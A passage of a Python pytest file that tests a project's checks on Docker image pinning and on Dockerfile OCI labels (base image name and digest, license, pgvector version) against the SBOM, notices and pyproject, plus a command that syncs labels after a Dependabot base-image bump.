        'docker run --rm "postgres:19@sha256:' + "a" * 64 + '"',
        'image="${IMAGE:-groovemap-postgres:local}"',
        "# docker run postgres:19",
        "      name: Pinned frontend docker/dockerfile:1",
    ],
)
def test_a_pinned_documented_or_commented_image_is_accepted(line: str) -> None:
    assert image_inputs.unpinned_images(line, "x") == []


def test_an_unpinned_image_in_a_script_fails_the_check(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    image_inputs.check(root)
    script = root / "scripts/collation-proof.sh"
    script.write_text(script.read_text().replace('$(python3 "${root}/scripts/image_inputs.py" control)', "postgres:${new_major}"))
    with pytest.raises(PolicyError, match=r"collation-proof\.sh:\d+: postgres:\$\{new_major\}"):
        image_inputs.check(root)


def test_main_prints_the_control(capsys: pytest.CaptureFixture[str]) -> None:
    assert image_inputs.main(["control"]) == 0
    assert capsys.readouterr().out.strip() == image_inputs.control(CONTROL)


# The Dockerfile as it was before the base labels: no base.name or base.digest, and a license label
# that disagreed with the SBOM and the third-party notice (both MIT).
INPUTS = image_inputs.parse(DOCKERFILE)
BASE_LABEL_LINES = (
    '      org.opencontainers.image.base.name="docker.io/library/postgres:19-alpine" \\\n',
    f'      org.opencontainers.image.base.digest="sha256:{INPUTS.base_digest}" \\\n',
)
OLD_DOCKERFILE = (
    DOCKERFILE.replace(BASE_LABEL_LINES[0], "")
    .replace(BASE_LABEL_LINES[1], "")
    .replace('org.opencontainers.image.licenses="MIT"', 'org.opencontainers.image.licenses="MIT AND PostgreSQL"')
)


def test_the_base_labels_restate_the_from_line() -> None:
    found = image_inputs.labels(DOCKERFILE)
    assert found["org.opencontainers.image.base.name"] == f"docker.io/library/{INPUTS.base_repository}:{INPUTS.base_tag}"
    assert found["org.opencontainers.image.base.digest"] == f"sha256:{INPUTS.base_digest}"
    assert found["org.opencontainers.image.licenses"] == image_inputs.project_license(ROOT) == "MIT"
    assert found["org.opencontainers.image.created"] == "${BUILD_DATE}"
    image_inputs.check_labels(DOCKERFILE, INPUTS, "MIT")


def test_the_old_dockerfile_fails_the_label_check() -> None:
    assert all(line in DOCKERFILE for line in BASE_LABEL_LINES)
    assert OLD_DOCKERFILE != DOCKERFILE
    with pytest.raises(PolicyError, match=r"base\.name is None"):
        image_inputs.check_labels(OLD_DOCKERFILE, INPUTS, "MIT")


def test_a_from_only_digest_bump_fails_naming_the_label_value() -> None:
    # Dependabot rewrites the FROM line and nothing else.
    bumped = DOCKERFILE.replace(f"FROM postgres:19-alpine@sha256:{INPUTS.base_digest}", "FROM postgres:19-alpine@sha256:" + "f" * 64)
    assert bumped != DOCKERFILE
    with pytest.raises(
        PolicyError, match=rf"base\.digest is 'sha256:{INPUTS.base_digest}'.*run `just sync-base-labels` to set it to 'sha256:f{{64}}'"
    ):
        image_inputs.check_labels(bumped, image_inputs.parse(bumped), "MIT")


def test_a_tag_bump_fails_on_the_base_name() -> None:
    bumped = DOCKERFILE.replace("FROM postgres:19-alpine@", "FROM postgres:19.1-alpine3.25@")
    with pytest.raises(PolicyError, match=r"set it to 'docker\.io/library/postgres:19\.1-alpine3\.25'"):
        image_inputs.check_labels(bumped, image_inputs.parse(bumped), "MIT")


def test_the_old_license_label_is_refused() -> None:
    old = DOCKERFILE.replace('licenses="MIT"', 'licenses="MIT AND PostgreSQL"')
    with pytest.raises(PolicyError, match=r"licenses is 'MIT AND PostgreSQL'.*'MIT'"):
        image_inputs.check_labels(old, INPUTS, "MIT")


def test_check_refuses_the_old_dockerfile(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    image_inputs.check(root)
    (root / "Dockerfile").write_text(OLD_DOCKERFILE)
    with pytest.raises(PolicyError, match=r"base\.name"):
        image_inputs.check(root)


def test_check_refuses_a_label_that_disagrees_with_pyproject(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    (root / "pyproject.toml").write_text((root / "pyproject.toml").read_text().replace('license = "MIT"', 'license = "Apache-2.0"'))
    with pytest.raises(PolicyError, match=r"licenses this project as 'Apache-2\.0'"):
        image_inputs.check(root)
    (root / "pyproject.toml").write_text('[project]\nname = "x"\nversion = "18.6.0"\n')
    with pytest.raises(PolicyError, match="must state the project's license"):
        image_inputs.check(root)


@pytest.mark.parametrize(
    ("label", "message"),
    [
        ("LABEL a=1 a=2", "set twice"),
        ("LABEL a 1", "key=value"),
    ],
)
def test_malformed_labels_are_refused(label: str, message: str) -> None:
    with pytest.raises(PolicyError, match=message):
        image_inputs.labels("FROM x\n" + label + "\n")


def test_the_label_sbom_and_notices_state_one_license(tmp_path: Path) -> None:
    # Before, the label said "MIT AND PostgreSQL" while sbom.json and THIRD_PARTY_NOTICES.json said MIT.
    root = _copy_repo(tmp_path)
    image_inputs.release("v18.6.0", root)
    sbom = json.loads((root / "dist/sbom.json").read_text())
    notices = json.loads((root / "dist/THIRD_PARTY_NOTICES.json").read_text())
    label = image_inputs.labels((root / "Dockerfile").read_text())["org.opencontainers.image.licenses"]
    assert sbom["metadata"]["component"]["licenses"] == [{"license": {"id": label}}]
    assert notices["license"] == label == image_inputs.project_license(root)
    # The third-party licenses stay on their components.
    assert {component["licenses"][0]["license"]["id"] for component in sbom["components"]} == {"PostgreSQL"}


def test_a_compound_license_is_a_cyclonedx_expression() -> None:
    assert image_inputs.cyclonedx_license("MIT") == {"license": {"id": "MIT"}}
    assert image_inputs.cyclonedx_license("MIT OR Apache-2.0") == {"expression": "MIT OR Apache-2.0"}


def _labelled(**overrides: str) -> dict[str, object]:
    found = {
        **INPUTS.base_labels,
        "io.groovemap.pgvector.version": INPUTS.pgvector_version,
        "io.groovemap.pgvector.commit": INPUTS.pgvector_commit,
        "org.opencontainers.image.licenses": "MIT",
        "org.opencontainers.image.created": "2026-12-24T12:00:00+00:00",
        "org.opencontainers.image.revision": "a" * 40,
        "org.opencontainers.image.version": "local",
        **overrides,
    }
    return {"Config": {"Labels": found}}


def test_a_built_image_with_its_labels_is_accepted() -> None:
    assert image_inputs.check_image_labels(_labelled(), INPUTS, "MIT").startswith("ok: the image's labels name its base docker.io/library/postgres:")


@pytest.mark.parametrize(
    ("image", "message"),
    [
        # What `docker image inspect` showed for a `just image` build before: no base labels, and
        # empty created and revision (only VERSION was passed).
        (
            {
                "Config": {
                    "Labels": {
                        "org.opencontainers.image.licenses": "MIT AND PostgreSQL",
                        "org.opencontainers.image.created": "",
                        "org.opencontainers.image.revision": "",
                        "org.opencontainers.image.version": "local",
                    }
                }
            },
            r"base\.name=None",
        ),
        (_labelled(**{"org.opencontainers.image.created": "", "org.opencontainers.image.revision": ""}), "created, .*revision labels are empty"),
        (_labelled(**{"org.opencontainers.image.base.digest": "sha256:" + "0" * 64}), r"base\.digest='sha256:0{64}'"),
        (_labelled(**{"org.opencontainers.image.licenses": "MIT AND PostgreSQL"}), "licenses='MIT AND PostgreSQL'"),
        (_labelled(**{"io.groovemap.pgvector.commit": "f" * 40}), "pgvector.commit='f{40}'"),
        (_labelled(**{"io.groovemap.pgvector.version": "v0.0.1"}), r"pgvector\.version='v0\.0\.1'"),
        ({"Config": {"Labels": None}}, "do not match"),
    ],
)
def test_a_built_image_with_wrong_or_empty_labels_is_refused(image: dict[str, object], message: str) -> None:
    with pytest.raises(PolicyError, match=message):
        image_inputs.check_image_labels(image, INPUTS, "MIT")


def test_main_checks_a_built_images_labels(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    (tmp_path / "image.json").write_text(json.dumps([_labelled()]))
    assert image_inputs.main(["image-labels", str(tmp_path / "image.json")]) == 0
    assert capsys.readouterr().out.startswith("ok:")
    assert "image_inputs.py image-labels" in (ROOT / "scripts/smoke-image.sh").read_text()


BUMPED_DIGEST = "e" * 64


def _bumped(tag: str = "19-alpine") -> str:
    """What a Dependabot base bump leaves: a new digest (and maybe tag) on the FROM line, nothing else changed."""
    old = f"FROM postgres:19-alpine@sha256:{INPUTS.base_digest}"
    assert old in DOCKERFILE
    return DOCKERFILE.replace(old, f"FROM postgres:{tag}@sha256:{BUMPED_DIGEST}")


def test_sync_labels_fixes_a_from_only_bump_and_a_second_run_changes_nothing() -> None:
    bumped = _bumped("19.1-alpine3.25")
    with pytest.raises(PolicyError, match="just sync-base-labels"):
        image_inputs.check_labels(bumped, image_inputs.parse(bumped), "MIT")
    synced = image_inputs.sync_labels(bumped)
    image_inputs.check_labels(synced, image_inputs.parse(synced), "MIT")
    found = image_inputs.labels(synced)
    assert found["org.opencontainers.image.base.name"] == "docker.io/library/postgres:19.1-alpine3.25"
    assert found["org.opencontainers.image.base.digest"] == f"sha256:{BUMPED_DIGEST}"
    # Only the two label lines change; everything else is kept byte for byte.
    changed = [(old, new) for old, new in zip(bumped.splitlines(), synced.splitlines(), strict=True) if old != new]
    assert [old.split("=", 1)[0].strip() for old, _ in changed] == ["org.opencontainers.image.base.name", "org.opencontainers.image.base.digest"]
    assert image_inputs.sync_labels(synced) == synced
    assert image_inputs.sync_labels(DOCKERFILE) == DOCKERFILE


def test_sync_labels_accepts_an_unquoted_value() -> None:
    unquoted = _bumped().replace(f'base.digest="sha256:{INPUTS.base_digest}"', f"base.digest=sha256:{INPUTS.base_digest}")
    assert image_inputs.labels(image_inputs.sync_labels(unquoted))["org.opencontainers.image.base.digest"] == f"sha256:{BUMPED_DIGEST}"


@pytest.mark.parametrize(
    ("dockerfile", "message"),
    [
        (OLD_DOCKERFILE, "exactly once to sync it; found 0"),
        (DOCKERFILE + '\nLABEL org.opencontainers.image.base.name="x"\n', "exactly once to sync it; found 2"),
        (DOCKERFILE.replace("LABEL org.opencontainers.image.title", "# org.opencontainers.image.title"), "in a LABEL instruction"),
    ],
)
def test_sync_labels_refuses_what_it_cannot_rewrite(dockerfile: str, message: str) -> None:
    with pytest.raises(PolicyError, match=message):
        image_inputs.sync_labels(dockerfile)


def test_main_syncs_the_labels_in_place(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    root = _copy_repo(tmp_path)
    monkeypatch.setattr(image_inputs, "ROOT", root)
    (root / "Dockerfile").write_text(_bumped())
    with pytest.raises(PolicyError, match="just sync-base-labels"):
        image_inputs.check(root)
    assert image_inputs.main(["sync-labels"]) == 0
    assert capsys.readouterr().out.startswith("ok: the base labels set the FROM line, postgres:19-alpine@sha256:e")
    synced = (root / "Dockerfile").read_text()
    assert image_inputs.check(root).base_digest == BUMPED_DIGEST
    assert image_inputs.main(["sync-labels"]) == 0
    assert "already matched" in capsys.readouterr().out
    assert (root / "Dockerfile").read_text() == synced


def test_the_sync_recipe_runs_sync_labels() -> None:
    justfile = (ROOT / "Justfile").read_text()
    recipe = justfile.split("\nsync-base-labels:\n", 1)[1].split("\n\n", 1)[0]
    assert recipe.strip() == "uv run python scripts/image_inputs.py sync-labels"
    assert image_inputs.SYNC_COMMAND == "just sync-base-labels"


def _tracked() -> set[str]:
    listed = subprocess.run(["git", "-C", str(ROOT), "ls-files"], check=True, capture_output=True, text=True).stdout  # noqa: S603, S607
    return set(listed.splitlines())


def test_the_pin_check_reads_files_by_the_names_git_tracks() -> None:
    # `justfile` opened on macOS's case-insensitive disk but not on Linux CI, where git checks out `Justfile`.
    read = {str(path.relative_to(ROOT)) for path in image_inputs.image_pin_files(ROOT)}
    assert f"{image_inputs.JUSTFILE}" in read
    assert read <= _tracked(), sorted(read - _tracked())
